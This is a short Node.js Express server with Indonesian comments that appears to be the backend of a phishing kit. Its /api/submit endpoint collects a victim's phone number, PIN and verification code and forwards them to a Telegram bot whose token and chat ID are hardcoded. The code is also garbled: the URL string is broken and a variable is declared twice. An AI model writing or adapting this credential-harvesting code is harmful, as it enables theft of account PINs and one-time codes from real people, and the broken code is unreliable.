const express = require('express');
const app = express();
const axios = require('axios');

const TELEGRAM_TOKEN = '8729516107:AAHZXq0V9F6JUPU3ts8kO3Q67FghIv4ZbzI';
const TELEGRAM_CHAT_ID = '392836663';

app.use(express.json());

app.post('/api/submit', (req, res) => {
  const data = req.body;
  // Simpan data ke database
  console.log(data);

  // Kirim notifikasi ke Telegram
  const url = `https:                                                     
  const params = {
    chat_id: TELEGRAM_CHAT_ID,
    text: `//api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`;
  const params = {
    chat_id: TELEGRAM_CHAT_ID,
    text: `Nomor Handphone: ${data.phone}\nPIN: ${data.pin}\nKode: ${data.kode}`
  };
  axios.post(url, params)
    .then((response) => console.log(response.data))
    .catch((error) => console.error(error));

  res.send({ message: 'Success' });
});

app.listen(3000, () => {
  console.log('Server berjalan di port 3000');
});

